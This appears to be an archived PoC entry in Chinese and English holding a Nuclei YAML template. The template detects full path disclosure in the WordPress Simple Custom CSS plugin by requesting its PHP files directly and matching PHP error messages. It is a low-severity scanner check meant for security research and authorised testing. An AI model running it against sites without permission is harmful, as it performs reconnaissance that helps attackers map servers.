---
title: 'wp-simple-custom-css-fpd: WordPress Simple Custom CSS Plugin - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Simple Custom CSS Plugin
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-simple-custom-css-fpd.yaml
biupoc_url: https://poc.biu.life/ti/N2fvZzF-BjYijmA103Hy2TmFhxZoUog6fmcc-6leTFUsY-3blp2i388PcdlJfdH0ff8gS3JDuKe3dhK2YUSW8B38GZAEBIf24MXKkOAxEw1gQ46CTA9qLT3BKsMMijhRanw
references:
- https://s4e.io/tools/wordpress-simple-custom-css-plugin-full-path-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates/pull/14575
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20513254318
- https://cve.imfht.com/poc_detail/87b30355039a8dd6e640ee6be09fc3e98be5a638
---

# wp-simple-custom-css-fpd: WordPress Simple Custom CSS Plugin - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/N2fvZzF-BjYijmA103Hy2TmFhxZoUog6fmcc-6leTFUsY-3blp2i388PcdlJfdH0ff8gS3JDuKe3dhK2YUSW8B38GZAEBIf24MXKkOAxEw1gQ46CTA9qLT3BKsMMijhRanw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Simple Custom CSS Plugin
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

Detected WordPress Simple Custom CSS plugin internal file system path was exposed through direct file access.

## PoC

```yaml
id: wp-simple-custom-css-fpd

info:
  name: WordPress Simple Custom CSS Plugin - Full Path Disclosure
  author: 0x_Akoko
  severity: low
  description: |
    Detected WordPress Simple Custom CSS plugin internal file system path was exposed through direct file access.
  reference:
    - https://wordpress.org/plugins/simple-custom-css/
  metadata:
    max-request: 4
    verified: false
    publicwww-query: "/plugins/simple-custom-css/"
  tags: debug,wordpress,fpd,vuln,simple-custom-css,wp-plugin

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/simple-custom-css/simple-custom-css.php"
      - "{{BaseURL}}/wp-content/plugins/simple-custom-css/includes/admin.php"
      - "{{BaseURL}}/wp-content/plugins/simple-custom-css/includes/public.php"
      - "{{BaseURL}}/wp-content/plugins/simple-custom-css/includes/customizer.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "plugins/simple-custom-css/")'
          - 'contains_all(body, "Fatal error", "Uncaught Error:") || contains_all(body, "Warning:","failed to open stream")'
        condition: and
# digest: 4b0a00483046022100ba2c83a0b728b16117a15e110d02b187522166de01fdc0c9a7a8eb3f1b839a1002210080d268aad01c3eb200be19998b34dc8a1df7cd757325ebb9dfc06d255175f17f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-simple-custom-css-fpd-wordpress-simple-custom-css-plugin-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-simple-custom-css-fpd-wordpress-simple-custom-css-plugin-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-simple-custom-css-fpd.yaml
- https://s4e.io/tools/wordpress-simple-custom-css-plugin-full-path-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates/pull/14575
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20513254318
- https://cve.imfht.com/poc_detail/87b30355039a8dd6e640ee6be09fc3e98be5a638
